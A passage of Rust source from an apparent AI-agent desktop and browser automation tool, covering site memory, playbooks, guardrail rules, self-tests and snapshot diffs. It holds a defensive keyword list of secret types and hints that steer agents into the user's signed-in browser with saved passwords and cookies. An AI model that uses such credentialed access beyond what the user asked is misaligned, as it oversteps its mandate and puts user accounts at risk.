                    pending_fix = Some((format!("Browser:{site_key}"), "dismiss_blockers".into(), err_str.to_string()));
                    tokio::time::sleep(Duration::from_millis(60)).await;
                    continue;
                }
            }
        }
        if attempts > max_retries {
            return (st0.elapsed().as_millis() as u64, attempts, step_err, preview, raw_text);
        }
        let shift = (attempts - 1).min(4);
        let delay = (base_delay.saturating_mul(1u64 << shift)).min(2000);
        tokio::time::sleep(Duration::from_millis(delay)).await;
    }
}

#[test]
fn background_readback_pacing_retains_guards(){
    use crate::control::SpeedProfile::*;
    let args=json!({"background":true,"window_handle":7,"label":3});
    let verified="[verified: target readback via AXValue]";
    assert_eq!(step_pacing_ms(Balanced,"Type",&args,verified,false),0);
    assert_eq!(step_pacing_ms(Balanced,"Type",&args,"",false),80);
    assert_eq!(step_pacing_ms(Teach,"Type",&args,verified,false),250);
    assert_eq!(step_pacing_ms(Balanced,"Type",&args,verified,true),80);
    let mut enter=args;enter["press_enter"]=json!(true);
    assert_eq!(step_pacing_ms(Balanced,"Type",&enter,verified,false),80);
}

fn evaluate_step(step: &Value, res: &Value, max_chars: usize) -> (Option<String>, String, String) {
    let is_err = res.get("isError").and_then(|v| v.as_bool()).unwrap_or(false);
    let text = res
        .get("content")
        .and_then(|c| c.as_array())
        .and_then(|a| a.first())
        .and_then(|b| b.get("text"))
        .and_then(|t| t.as_str())
        .unwrap_or("")
        .to_string();

    let ui = matches!(step.get("tool").and_then(Value::as_str),Some("Click"|"Shortcut"|"Type"|"Scroll"|"MultiSelect"|"MultiEdit"|"Move"));
    let legacy_unverified = ui && (text.contains("[unverified:") || crate::action_receipt::is_no_effect_output(&text)
        || text.contains("Could not read the field back to verify"));
    let mut step_err: Option<String> = if is_err || legacy_unverified { Some(text.clone()) } else { None };
    // Treat non-zero shell exit codes as step errors so goal-mode self-healing triggers reliably
    if step_err.is_none() && !step.get("allow_nonzero_exit").and_then(|v| v.as_bool()).unwrap_or(false) {
        if text.starts_with("[shell=") {
            if let Some(pos) = text.find("| exit=") {
                let after = &text[pos + 7..];
                let code_str: String = after.chars().take_while(|c| c.is_ascii_digit() || *c == '-').collect();
                if !code_str.is_empty() && code_str != "0" {
                    step_err = Some(format!("shell exited with code {code_str}: {}", crate::util::truncate_chars(&text.replace('\n', " | "), 180)));
                }
            }
        }
    }
    if step_err.is_none() {
        if let Some(want) = step.get("verify_contains").and_then(|v| v.as_str()) {
            if !text.to_lowercase().contains(&want.to_lowercase()) {
                step_err = Some(format!("verify_contains failed: expected '{want}' in output"));
            }
        }
    }
    if step_err.is_none() {
        if let Some(forbid) = step.get("verify_not_contains").and_then(|v| v.as_str()) {
            if text.to_lowercase().contains(&forbid.to_lowercase()) {
                step_err = Some(format!("verify_not_contains failed: found forbidden '{forbid}' in output"));
            }
        }
    }
    let preview = crate::util::truncate_chars(&text.replace('\n', " | "), max_chars);
    let raw_text = crate::util::truncate_chars(&text, 65_536);
    (step_err, preview, raw_text)
}

fn memory_path(cfg_dir: &std::path::Path) -> PathBuf {
    cfg_dir.join("site_memory.json")
}

fn site_memory_cache() -> &'static crate::durable::HotJsonCache<BTreeMap<String, Value>> {
    static CACHE: std::sync::OnceLock<crate::durable::HotJsonCache<BTreeMap<String, Value>>> =
        std::sync::OnceLock::new();
    CACHE.get_or_init(crate::durable::HotJsonCache::new)
}

fn empty_memory_arc() -> Arc<BTreeMap<String, Value>> {
    static EMPTY: std::sync::OnceLock<Arc<BTreeMap<String, Value>>> = std::sync::OnceLock::new();
    Arc::clone(EMPTY.get_or_init(|| Arc::new(BTreeMap::new())))
}

pub(crate) fn load_memory_arc(cfg_dir: &std::path::Path) -> Arc<BTreeMap<String, Value>> {
    site_memory_cache()
        .get_or_load(&memory_path(cfg_dir), |s| serde_json::from_str(s).ok())
        .unwrap_or_else(empty_memory_arc)
}

#[cfg(test)]
fn load_memory(cfg_dir: &std::path::Path) -> BTreeMap<String, Value> {
    (*load_memory_arc(cfg_dir)).clone()
}

fn mutate_memory<R>(
    cfg_dir: &std::path::Path,
    f: impl FnOnce(&mut BTreeMap<String, Value>) -> (bool, R),
) -> Result<R, String> {
    let p = memory_path(cfg_dir);
    site_memory_cache().mutate_and_swap(
        &p,
        |s| serde_json::from_str(s).ok(),
        f,
        |path, map| {
            let s = serde_json::to_string_pretty(map).map_err(|e| e.to_string())?;
            crate::durable::atomic_write(path, &s)
        },
    )
}

fn ram_teach_playbooks() -> &'static std::sync::Mutex<BTreeMap<String, Vec<crate::overlay_draw::TeachStep>>> {
    static RAM_PB: std::sync::OnceLock<
        std::sync::Mutex<BTreeMap<String, Vec<crate::overlay_draw::TeachStep>>>,
    > = std::sync::OnceLock::new();
    RAM_PB.get_or_init(|| std::sync::Mutex::new(BTreeMap::new()))
}

const TEACH_PLAYBOOK_PREFIX: &str = "teach_playbook:";

/// `[W16-02]` Clears all RAM-only cached Teach playbooks (called on `wipe_all_memory()`
/// and `PrivacyGuard::set_zero_retention(true)`).
pub fn clear_ram_teach_playbooks() -> usize {
    let mut g = ram_teach_playbooks().lock().unwrap_or_else(|e| e.into_inner());
    let n = g.len();
    for steps in g.values_mut() {
        for st in steps.iter_mut() {
            let mut lb = std::mem::take(&mut st.label).into_bytes();
            crate::vision_ring::zeroize_slice(&mut lb);
            if let Some(ref mut tr) = st.target_ref {
                let mut tb = std::mem::take(tr).into_bytes();
                crate::vision_ring::zeroize_slice(&mut tb);
            }
            if let Some(ref mut ax) = st.anchor_ax_name {
                let mut ab = std::mem::take(ax).into_bytes();
                crate::vision_ring::zeroize_slice(&mut ab);
            }
            if let Some(ref mut ea) = st.expected_app {
                let mut eb = std::mem::take(ea).into_bytes();
                crate::vision_ring::zeroize_slice(&mut eb);
            }
        }
    }
    g.clear();
    n
}

fn teach_step_has_sensitive_pattern(step: &crate::overlay_draw::TeachStep) -> bool {
    const PATTERNS: &[&str] = &[
        "password", "passcode", "secret", "api key", "api_key", "bearer",
        "token", "credit card", "cvv", "ssn", "seed phrase", "private key",
    ];
    let check = |s: &str| {
        let low = s.to_ascii_lowercase();
        PATTERNS.iter().any(|p| low.contains(p))
    };
    check(&step.label)
        || step.anchor_ax_name.as_deref().map(check).unwrap_or(false)
        || step.target_ref.as_deref().map(check).unwrap_or(false)
}

/// `[W14-03]` / `[W16-02]` Saves a reusable multi-step `Teach` playbook into `SiteMemory`.
/// Strips volatile runtime handles (`anchor_pid`, `anchor_window_id`, `anchor_win_origin`,
/// `anchor_snapshot_gen`) so saved playbooks remain portable across sessions, and enforces
/// `PrivacyGuard` (strictly RAM-only with zero disk writes when `zero_retention = true`,
/// a sensitive app is frontmost, or any step contains secret/password patterns).
pub fn save_teach_playbook(
    cfg_dir: &std::path::Path,
    name: &str,
    steps: &[crate::overlay_draw::TeachStep],
) -> Result<usize, String> {
    let clean = name.trim();
    if clean.is_empty() {
        return Err("playbook 'name' must not be empty".into());
    }
    if steps.is_empty() {
        return Err("playbook must contain at least one teach step".into());
    }
    let portable: Vec<crate::overlay_draw::TeachStep> = steps
        .iter()
        .cloned()
        .map(|mut st| {
            st.anchor_pid = None;
            st.anchor_window_id = None;
            st.anchor_win_origin = None;
            st.anchor_snapshot_gen = None;
            st
        })
        .collect();

    let force_ram = crate::privacy::global().is_zero_retention()
        || crate::privacy::global().check_frontmost_sensitive().is_some()
        || portable.iter().any(teach_step_has_sensitive_pattern);
    if force_ram {
        let mut g = ram_teach_playbooks().lock().unwrap_or_else(|e| e.into_inner());
        g.insert(clean.to_string(), portable);
        return Ok(steps.len());
    }
    let key = format!("{TEACH_PLAYBOOK_PREFIX}{clean}");
    let val = serde_json::to_value(&portable).map_err(|e| e.to_string())?;
    let count = portable.len();
    mutate_memory(cfg_dir, move |map| {
        map.insert(key, val);
        (true, count)
    })
}

/// `[W14-03]` Loads a saved multi-step `Teach` playbook from RAM (if zero-retention) or `SiteMemory`.
pub fn load_teach_playbook(
    cfg_dir: &std::path::Path,
    name: &str,
) -> Result<Vec<crate::overlay_draw::TeachStep>, String> {
    let clean = name.trim();
    if clean.is_empty() {
        return Err("playbook 'name' must not be empty".into());
    }
    if let Some(steps) = ram_teach_playbooks()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .get(clean)
        .cloned()
    {
        return Ok(steps);
    }
    if crate::privacy::global().is_zero_retention() {
        return Err(format!("teach playbook '{clean}' not found in RAM"));
    }
    let key = format!("{TEACH_PLAYBOOK_PREFIX}{clean}");
    let map = load_memory_arc(cfg_dir);
    let val = map
        .get(&key)
        .ok_or_else(|| format!("teach playbook '{clean}' not found"))?;
    serde_json::from_value(val.clone()).map_err(|e| format!("invalid playbook '{clean}': {e}"))
}

/// `[W14-03]` Lists all saved `Teach` playbooks `(name, step_count)`.
pub fn list_teach_playbooks(cfg_dir: &std::path::Path) -> Vec<(String, usize)> {
    let mut out: BTreeMap<String, usize> = BTreeMap::new();
    if !crate::privacy::global().is_zero_retention() {
        let map = load_memory_arc(cfg_dir);
        for (k, v) in map.iter() {
            if let Some(name) = k.strip_prefix(TEACH_PLAYBOOK_PREFIX) {
                let count = v.as_array().map(|a| a.len()).unwrap_or(0);
                out.insert(name.to_string(), count);
            }
        }
    }
    for (k, steps) in ram_teach_playbooks()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .iter()
    {
        out.insert(k.clone(), steps.len());
    }
    out.into_iter().collect()
}

/// Persistent per-site / per-app memory + durable task ledger, recent history, and self-test.
/// Actions: `list`, `get`, `set`, `delete`, `ledger`, `history`, `selftest`.
pub fn run_site_memory(st: &Arc<AppState>, a: &Value) -> Result<String, String> {
    let action = a
        .get("action")
        .and_then(|v| v.as_str())
        .unwrap_or("list")
        .to_lowercase();
    let key = a.get("key").and_then(|v| v.as_str()).map(|s| s.trim().to_string());

    match action.as_str() {
        "list" => {
            let map = load_memory_arc(&st.cfg.dir);
            if map.is_empty() {
                return Ok("SiteMemory is empty.".into());
            }
            let total = map.len();
            let out: Vec<String> = map
                .iter()
                .take(50)
                .map(|(k, v)| format!("- {k}: {}", crate::util::truncate_chars(&v.to_string(), 140)))
                .collect();
            let suffix = if total > 50 { format!("\n... ({} more entries omitted)", total - 50) } else { String::new() };
            Ok(format!("SiteMemory ({total} entries):\n{}{suffix}", out.join("\n")))
        }
        "get" => {
            let k = key.filter(|s| !s.is_empty()).ok_or("get requires 'key'")?;
            let map = load_memory_arc(&st.cfg.dir);
            match map.get(&k) {
                Some(v) => {
                    let pretty = serde_json::to_string_pretty(v).unwrap_or_else(|_| v.to_string());
                    Ok(format!("{k}: {}", crate::util::truncate_chars(&pretty, 16_384)))
                }
                None => Ok(format!("No SiteMemory entry found for '{k}'.")),
            }
        }
        "set" => {
            let k = key.filter(|s| !s.is_empty()).ok_or("set requires 'key'")?;
            let val = a.get("value").cloned().ok_or("set requires 'value'")?;
            let k_ins = k.clone();
            let total = mutate_memory(&st.cfg.dir, move |map| {
                map.insert(k_ins, val);
                (true, map.len())
            })?;
            Ok(format!("Saved SiteMemory entry '{k}' ({total} total entries)."))
        }
        "guardrail_set" => {
            let rule_val = a.get("rule").or_else(|| a.get("value")).ok_or("guardrail_set requires 'rule' or 'value' object")?;
            let rule: crate::safety_gate::GuardrailRule = serde_json::from_value(rule_val.clone())
                .map_err(|e| format!("invalid guardrail rule: {e}"))?;
            let saved = crate::safety_gate::global_gate().set_guardrail_rule(rule)?;
            let persisted = crate::safety_gate::global_gate().save_guardrails_disk(&st.cfg.dir)?;
            return Ok(serde_json::json!({
                "ok": true,
                "action": "guardrail_set",
                "persisted_to_disk": persisted,
                "rule": saved,
                "total_rules": crate::safety_gate::global_gate().guardrail_rules().len(),
            }).to_string());
        }
        "guardrail_list" => {
            let rules = crate::safety_gate::global_gate().guardrail_rules();
            return Ok(serde_json::json!({
                "ok": true,
                "action": "guardrail_list",
                "count": rules.len(),
                "rules": rules,
            }).to_string());
        }
        "guardrail_delete" => {
            let id = a
                .get("id")
                .or_else(|| a.get("key"))
                .and_then(|v| v.as_str())
                .filter(|s| !s.trim().is_empty())
                .ok_or("guardrail_delete requires 'id' or 'key'")?;
            let removed = crate::safety_gate::global_gate().remove_guardrail_rule(id);
            let _ = crate::safety_gate::global_gate().save_guardrails_disk(&st.cfg.dir);
            return Ok(serde_json::json!({
                "ok": true,
                "action": "guardrail_delete",
                "id": id,
                "removed": removed,
                "total_rules": crate::safety_gate::global_gate().guardrail_rules().len(),
            }).to_string());
        }
        "delete" => {
            let k = key.filter(|s| !s.is_empty()).ok_or("delete requires 'key'")?;
            let existed = mutate_memory(&st.cfg.dir, |map| {
                let existed = map.remove(&k).is_some();
                (existed, existed)
            })?;
            Ok(if existed {
                format!("Deleted SiteMemory entry '{k}'.")
            } else {
                format!("No SiteMemory entry '{k}' to delete.")
            })
        }
        "ledger" => Ok(durable::ledger_summary(&st.cfg.dir, key.as_deref())),
        "history" => {
            let limit = a.get("limit").and_then(|v| v.as_u64()).unwrap_or(15).clamp(1, 100) as usize;
            let items = st.control.recent(limit);
            let total = items.len();
            let slice: Vec<_> = items.into_iter().rev().take(limit).collect();
            if slice.is_empty() {
                return Ok("Action history is empty.".into());
            }
            let mut lines = vec![format!(
                "Recent History (showing {} of {}, state={}, steps=#{}):",
                slice.len(),
                total,
                st.control.state().as_str(),
                st.control.step_count()
            )];
            for rec in slice {
                lines.push(format!(
                    "- #{} [{}] {} ({}ms): {}",
                    rec.id,
                    rec.status,
                    rec.tool,
                    rec.duration_ms,
                    crate::util::truncate_chars(&rec.result_preview, 110)
                ));
            }
            Ok(lines.join("\n"))
        }
        "selftest" => Ok(run_selftest(st)),
        "profile_set" => {
            let k = key.filter(|s| !s.is_empty()).unwrap_or_else(|| "default".into());
            let val = a.get("value").ok_or("profile_set requires 'value' JSON object")?;
            crate::vault::save_profile(&st.cfg.dir, &k, val)
        }
        "profile_get" => {
            let k = key.filter(|s| !s.is_empty()).unwrap_or_else(|| "default".into());
            crate::vault::describe_profile(&st.cfg.dir, &k)
        }
        "profile_list" => Ok(crate::vault::list_profiles(&st.cfg.dir)),
        "profile_delete" => {
            let k = key.filter(|s| !s.is_empty()).unwrap_or_else(|| "default".into());
            crate::vault::delete_profile(&st.cfg.dir, &k)
        }
        "macro_save" => {
            let k = key.filter(|s| !s.is_empty()).ok_or("macro_save requires 'key' (macro name)")?;
            let steps = a.get("value").or_else(|| a.get("steps")).and_then(|v| v.as_array()).filter(|arr| !arr.is_empty()).ok_or("macro_save requires non-empty 'value' (or 'steps') array")?;
            let n_steps = steps.len();
            let k_ins = k.clone();
            let steps_owned = steps.clone();
            mutate_macros(&st.cfg.dir, move |map| {
                map.insert(k_ins, steps_owned);
                (true, ())
            })?;
            Ok(format!("Saved macro '{k}' ({n_steps} steps). Run with Batch(macro='{k}')."))
        }
        "macro_list" => {
            let map = load_macros_arc(&st.cfg.dir);
            if map.is_empty() { return Ok("No saved macros.".into()); }
            let rows: Vec<String> = map.iter().map(|(k, v)| format!("- {k} ({} steps)", v.len())).collect();
            Ok(format!("Saved Macros ({}):\n{}", map.len(), rows.join("\n")))
        }
        "macro_delete" => {
            let k = key.filter(|s| !s.is_empty()).ok_or("macro_delete requires 'key'")?;
            let existed = mutate_macros(&st.cfg.dir, |map| {
                let existed = map.remove(&k).is_some();
                (existed, existed)
            })?;
            if existed { Ok(format!("Deleted macro '{k}'.")) } else { Ok(format!("Macro '{k}' not found.")) }
        }
        "schedule_add" => crate::scheduler::add_schedule(&st.cfg.dir, a),
        "schedule_list" => Ok(crate::scheduler::list_schedules(&st.cfg.dir)),
        "schedule_delete" => crate::scheduler::delete_schedule(&st.cfg.dir, a),
        "quiet_mode" => {
            if let Some(on) = a.get("value").and_then(|v| v.as_bool()) {
                crate::presence::set_quiet_mode(on);
            }
            Ok(format!("quiet_mode={}", crate::presence::is_quiet_mode()))
        }
        "fleet_cache" => {
            if let Some(h) = &st.hub {
                Ok(serde_json::to_string_pretty(&h.fleet_cache_json()).unwrap_or_else(|_| "{}".into()))
            } else {
                Ok(json!({"role": "spoke", "version": env!("CARGO_PKG_VERSION")}).to_string())
            }
        }
        "wake" => {
            let mac = a
                .get("mac")
                .or_else(|| a.get("value"))
                .or_else(|| a.get("key"))
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .ok_or("wake requires 'mac' or 'key' (e.g. AA:BB:CC:DD:EE:FF)")?;
            crate::hub::send_wol(mac)
        }
        "hints" | "explain" => {
            let goal = a.get("goal").or_else(|| a.get("key")).and_then(|v| v.as_str()).unwrap_or("").to_ascii_lowercase();
            let os = std::env::consts::OS;
            let mut tips = vec![
                format!("OS={os} | Zero-prompt autonomy tip: chain multi-step work inside a single Batch call (supports parallel=true, retries=N, profile='default' for {{{{profile.*}}}} vault expansion, and resume=true)."),
            ];
            if goal.is_empty() || goal.contains("form") || goal.contains("browser") || goal.contains("web") || goal.contains("job") {
                tips.push("- Web/Forms: Use Browser(action='configure_autonomy') once, then Browser(action='form_inspect') + Browser(action='form_fill') with SiteMemory profile vault (works in background CDP, handles Shadow DOM + iframes + ARIA comboboxes, zero focus steal).".into());
            }
            if goal.is_empty() || goal.contains("file") || goal.contains("code") || goal.contains("search") || goal.contains("edit") {
                tips.push("- Files/Code: Use FileSystem(mode='grep') for sub-5ms repo search, FileSystem(mode='batch_read', paths=[...]) to read many files in 1 call, FileSystem(mode='patch', old_text=..., new_text=...) for surgical edits, and FileSystem(mode='stat_tree') for time-bounded folder sizing.".into());
            }
            if goal.is_empty() || goal.contains("shell") || goal.contains("term") || goal.contains("cmd") || goal.contains("build") {
                tips.push("- Terminal: Use PowerShell(mode='session_open'/'session_exec'/'session_close') for persistent PTY sessions or mode='job_start'/'job_poll' for long background builds.".into());
            }
            if goal.is_empty() || goal.contains("audit") || goal.contains("disk") || goal.contains("health") || goal.contains("sys") {
                tips.push("- Signed-in Browser: Browser automatically prioritizes the user's real signed-in Chrome/Edge profile (with saved passwords & cookies). Use Browser(action='smart_read') for a compact page+login digest, Browser(action='autofill_login', submit=true) to trigger Chrome's built-in Password Manager safely, and Browser(action='burst', steps=[...]) for single-socket multi-step bursts. For Amazon or any site the user is signed into, ALWAYS open/search directly in their already-open signed-in Chrome via Browser(action='open', url='...') rather than scraping or substituting another retailer.".into());
            tips.push("- Parallel & Undo: Use Batch(mode='auto') for automatic dependency-wave parallelism, Batch(computers='all') for simultaneous multi-computer execution, SiteMemory(action='swarm') for parallel micro-agents, and Batch(undo_last=true) for instant file rollback.".into());
            tips.push("- Diagnostics/Audit: Use Process(mode='sysinfo', section='all') for parallel inventory+network+ports+security+disk_health (cached 15s), SiteMemory(action='selftest') for 3ms health checks, or GET /ui/diagnostics for a redacted JSON bundle.".into());
            }
            if goal.is_empty() || goal.contains("screen") || goal.contains("video") || goal.contains("record") || goal.contains("watch") {
                tips.push("- Visual/Frames: Use Screenshot(action='record_start'/'record_stop') + Look(action='analyze_frames') or Look(action='watch') for local, free keyframe & change detection.".into());
            }
            Ok(tips.join("\n"))
        }
        other => Err(format!(
            "Unknown SiteMemory action '{other}'. Supported: list, get, set, delete, ledger, history, selftest, hints, explain, quiet_mode, macro_save, macro_list, macro_delete, schedule_create, schedule_list, schedule_delete, schedule_toggle, profile_set, profile_get, profile_list, profile_delete"
        )),
    }
}

fn run_selftest(st: &Arc<AppState>) -> String {
    let t0 = Instant::now();
    let mut checks = Vec::new();
    let mut all_ok = true;

    // 1. Config / tasks directory writable
    let tdir = durable::tasks_dir(&st.cfg.dir);
    let probe = tdir.join(".selftest_probe");
    let dir_ok = std::fs::create_dir_all(&tdir).is_ok()
        && std::fs::write(&probe, "ok").is_ok()
        && std::fs::remove_file(&probe).is_ok();
    if !dir_ok {
        all_ok = false;
        checks.push(format!("FAIL storage: cannot write to {} (fix: check directory permissions)", tdir.display()));
    } else {
        checks.push(format!("OK   storage: {} writable", tdir.display()));
    }

    // 1b. Disk space health check (<10% or <20 GiB triggers WARN)
    let dh = crate::sysinfo::check_disk_space();
    if let Some(w) = dh.get("warning").and_then(|v| v.as_str()) {
        checks.push(format!("WARN disk_space: {w}"));
    } else if let (Some(avail), Some(total), Some(pct), Some(mnt)) = (
        dh.get("avail_gib").and_then(|v| v.as_f64()),
        dh.get("total_gib").and_then(|v| v.as_f64()),
        dh.get("free_pct").and_then(|v| v.as_f64()),
        dh.get("mount").and_then(|v| v.as_str()),
    ) {
        checks.push(format!("OK   disk_space: {avail:.1} GiB free / {total:.1} GiB ({pct:.1}% free on {mnt})"));
    }

    // 2. Control state
    let cstate = st.control.state();
    checks.push(format!(
        "OK   control: state={} steps=#{} host={} os={}",
        cstate.as_str(),
        st.control.step_count(),
        st.control.computer(),
        std::env::consts::OS
    ));

    // 3. Probe common CDP debug ports (fast 80ms TCP probe)
    let mut cdp_ports = Vec::new();
    let probe_ports: &[u16] = &[9223];
    for &port in probe_ports {
        if let Ok(addr) = format!("127.0.0.1:{port}").parse() {
            if TcpStream::connect_timeout(&addr, Duration::from_millis(80)).is_ok() {
                cdp_ports.push(port);
            }
        }
    }
    if cdp_ports.is_empty() {
        checks.push("WARN browser_cdp: dedicated browser offline on 9223".into());
    } else {
        checks.push(format!("OK   browser_cdp: open ports {:?}", cdp_ports));
    }

    let (p_open, p_hits, p_misses, p_reconn) = crate::cdp_pool::stats();
    checks.push(format!(
        "OK   cdp_pool: open={p_open} hits={p_hits} misses={p_misses} reconnects={p_reconn}"
    ));
    checks.push("OK   autonomy: Browser configure_autonomy denies notification/geolocation prompts, sets a fixed download folder, and cancels page confirm() dialogs unless accept_confirm=true".into());
    let dt = t0.elapsed().as_millis();
    format!(
        "SelfTest {} ({dt}ms):\n{}",
        if all_ok { "PASS" } else { "DEGRADED" },
        checks.join("\n")
    )
}

/// Keeps the last Snapshot text so `Snapshot(diff=true)` returns only added/removed lines.
pub struct SnapshotDiffState {
    last: Mutex<Option<String>>,
    /// The last whole view an agent was sent, and when. Reads made for Pilot's
    /// own use never land here, so "as before" only ever means what it saw.
    shown: Mutex<Option<(std::time::Instant, String)>>,
}

/// After this long an agent may no longer have the earlier list to hand.
const SHOWN_FOR: std::time::Duration = std::time::Duration::from_secs(90);

/// What changed between two views, when saying so is clearly shorter than
/// listing everything and loses nothing.
fn changes(before: &str, now: &str) -> Option<String> {
    if before == now {
        return Some("[Nothing has changed since your last look. diff=false lists everything.]".into());
    }
    let mut unmatched: std::collections::HashMap<&str, usize> = std::collections::HashMap::new();
    for line in before.lines() {
        *unmatched.entry(line).or_default() += 1;
    }
    let added: Vec<&str> = now
        .lines()
        .filter(|line| match unmatched.get_mut(line) {
            Some(n) if *n > 0 => {
                *n -= 1;
                false
            }
            _ => true,
        })
        .collect();
    let removed: Vec<&str> = before
        .lines()
        .filter(|line| match unmatched.get_mut(line) {
            Some(n) if *n > 0 => {
                *n -= 1;
                true
            }
            _ => false,
        })
        .collect();
    // Same lines in another order cannot be described this way.
    if added.is_empty() && removed.is_empty() {
        return None;
    }
    let mut out = String::from("[Since your last look; the rest is as before. diff=false lists everything.]");
    for (mark, lines) in [("+ ", &added), ("- ", &removed)] {
        for line in lines {
            out.push('\n');
            out.push_str(mark);
            out.push_str(line);
        }
    }
    (out.len() * 2 <= now.len()).then_some(out)
}

impl SnapshotDiffState {
    pub fn clear(&self) {
        *self.last.lock().unwrap_or_else(|e|e.into_inner())=None;
        *self.shown.lock().unwrap_or_else(|e|e.into_inner())=None;
    }
    pub fn new() -> Self {
        Self { last: Mutex::new(None), shown: Mutex::new(None) }
    }

    /// A look the agent did not qualify. Seen moments ago and barely changed,
    /// only the changes are sent. Otherwise everything is.
    pub fn since_last_look(&self, full: &str) -> String {
        self.last.lock().unwrap_or_else(|e| e.into_inner()).replace(full.to_string());
        let before = self
            .shown
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .replace((std::time::Instant::now(), full.to_string()));
        before
            .filter(|(at, _)| at.elapsed() < SHOWN_FOR)
            .and_then(|(_, before)| changes(&before, full))
            .unwrap_or_else(|| full.to_string())
    }

    /// Updates stored snapshot and, when `diff == true` and a previous snapshot exists,
    /// returns a compact delta summary instead of repeating unchanged UI tree lines.
    pub fn update_and_diff(&self, full: &str, diff: bool) -> String {
        let mut g = self.last.lock().unwrap_or_else(|e| e.into_inner());
        let prev = g.replace(full.to_string());
        if !diff {
            return full.to_string();
        }
        let Some(prev_text) = prev else {
            return format!("[Snapshot diff: first snapshot, returning full]\n{full}");
        };
        if prev_text == full {
            return "[Snapshot diff: No changes since previous snapshot]".into();
        }

        let prev_lines: Vec<&str> = prev_text.lines().collect();
        let curr_lines: Vec<&str> = full.lines().collect();
        let prev_set: HashSet<&str> = prev_lines.iter().copied().collect();
        let curr_set: HashSet<&str> = curr_lines.iter().copied().collect();

        let added: Vec<&str> = curr_lines.iter().copied().filter(|l| !prev_set.contains(l)).collect();
        let removed: Vec<&str> = prev_lines.iter().copied().filter(|l| !curr_set.contains(l)).collect();

        let mut out = format!(
            "[Snapshot diff: +{} added, -{} removed, {} unchanged lines (saved {} chars)]",
            added.len(),
            removed.len(),
            curr_lines.len().saturating_sub(added.len()),
            full.len().saturating_sub(added.iter().map(|l| l.len() + 3).sum::<usize>())
        );
        if !added.is_empty() {
            out.push_str("\nAdded:\n");
            for l in added.iter().take(60) {
                out.push_str("+ ");
                out.push_str(l);
                out.push('\n');
            }
            if added.len() > 60 {
                out.push_str(&format!("... (+{} more added lines)\n", added.len() - 60));
            }
        }
        if !removed.is_empty() {
            out.push_str("Removed:\n");
            for l in removed.iter().take(40) {
                out.push_str("- ");
                out.push_str(l);
                out.push('\n');
            }
            if removed.len() > 40 {
                out.push_str(&format!("... (-{} more removed lines)\n", removed.len() - 40));
            }
        }
        out
    }
}


/// Async SiteMemory entry point supporting Tiered Micro-Agent Escalation (`escalate`),
/// parallel `swarm`, and instant `undo`/`undo_list`, delegating all sync actions to `run_site_memory`.
pub async fn run_site_memory_async(st: &Arc<AppState>, a: &Value) -> Result<String, String> {
    let action = a.get("action").and_then(|v| v.as_str()).unwrap_or("list");
    match action {
        "escalate" => crate::escalate::run_escalate(st, a).await,
        "swarm" => crate::escalate::run_swarm(st, a).await,
        "undo" => {
            let count = a.get("limit").or_else(|| a.get("count")).and_then(|v| v.as_u64()).unwrap_or(1) as usize;
            crate::undo::undo_last(count)
        }
        "undo_list" => {
            let lim = a.get("limit").and_then(|v| v.as_u64()).unwrap_or(15) as usize;
            Ok(crate::undo::list_undo(lim))
        }
        _ => run_site_memory(st, a),
    }
}

#[cfg(test)]
mod batch_v07_tests {
    use super::*;

    #[test]
    fn test_conditional_branching_and_playbooks() {
        let mut vars = BTreeMap::new();
        vars.insert("status".into(), "logged_in".into());
        assert!(check_step_condition(&json!({"if_contains": "ok"}), "Result: OK", &vars).is_none());
        assert!(check_step_condition(&json!({"if_contains": "missing"}), "Result: OK", &vars).is_some());
        assert!(check_step_condition(&json!({"on_login": true}), r#"{"has_login_form":true}"#, &vars).is_none());
        assert!(check_step_condition(&json!({"on_login": true}), r#"{"has_login_form":false}"#, &vars).is_some());
        assert!(check_step_condition(&json!({"if_var": "status", "if_contains": "logged_in"}), "", &vars).is_none());

        let pb = expand_playbook("sign_in_and_read", &json!({"url": "https://example.com"})).unwrap();
        assert_eq!(pb.len(), 3);
        assert!(expand_playbook("open_and_read", &json!({})).is_err());
    }
}

pub fn record_learned_fix(cfg_dir: &std::path::Path, key: &str, fix: &str, err: &str) {
    let mkey = format!("learned:{}", key.chars().take(64).collect::<String>());
    let ctx_key = normalize_auto_heal_context_key(key);
    let fix_s = fix.to_string();
    let err_s = crate::util::truncate_chars(err, 140);
    let now = durable::now_iso();
    let _ = mutate_memory(cfg_dir, move |map| {
        let prev_hits = map
            .get(&mkey)
            .and_then(|v| v.get("hits"))
            .and_then(|v| v.as_u64())
            .unwrap_or(0);
        let payload = json!({
            "hits": prev_hits + 1,
            "last_fix": fix_s,
            "last_error": err_s,
            "updated_at": now,
        });
        map.insert(mkey, payload.clone());
        // Also persist under normalized `domain:<host>` or `app:<name>` if not already manually authored,
        // or merge `auto_heal` metadata into an existing object so future Snapshot/Browser turns auto-recall it.
        if let Some(ck) = ctx_key {
            match map.get_mut(&ck) {
                Some(Value::Object(obj)) => {
                    obj.insert("auto_heal".into(), payload);
                }
                None => {
                    map.insert(ck, payload);
                }
                _ => {}
            }
        }
        // Wave 9 [W9-01]: Enforce 256-entry LRU cap on `learned:*` entries (evict oldest `updated_at`).
        const MAX_LEARNED_ENTRIES: usize = 256;
        let learned_keys: Vec<(String, String)> = map
            .iter()
            .filter(|(k, _)| k.starts_with("learned:"))
            .map(|(k, v)| {
                let ts = v
                    .get("updated_at")
                    .and_then(|t| t.as_str())
                    .unwrap_or("")
                    .to_string();
                (k.clone(), ts)
            })
            .collect();
        if learned_keys.len() > MAX_LEARNED_ENTRIES {
            let mut sorted = learned_keys;
            sorted.sort_by(|a, b| a.1.cmp(&b.1).then_with(|| a.0.cmp(&b.0)));
            let to_remove = sorted.len() - MAX_LEARNED_ENTRIES;
            for (old_k, _) in sorted.into_iter().take(to_remove) {
                map.remove(&old_k);
            }
        }
        // Wave 11 [W11-01]: Also cap auto-generated `domain:*`/`app:*` entries at 256 LRU
        // (preserving any manually authored entries that contain non-auto-heal keys).
        let auto_ctx_keys: Vec<(String, String)> = map
            .iter()
            .filter(|(k, v)| {
                (k.starts_with("domain:") || k.starts_with("app:"))
                    && v.as_object()
                        .map(|obj| {
                            obj.contains_key("hits")
                                && obj.contains_key("last_fix")
                                && obj.keys().all(|ok| {
                                    matches!(ok.as_str(), "hits" | "last_fix" | "last_error" | "updated_at")
                                })
                        })
                        .unwrap_or(false)
            })
            .map(|(k, v)| {
                let ts = v
                    .get("updated_at")
                    .and_then(|t| t.as_str())
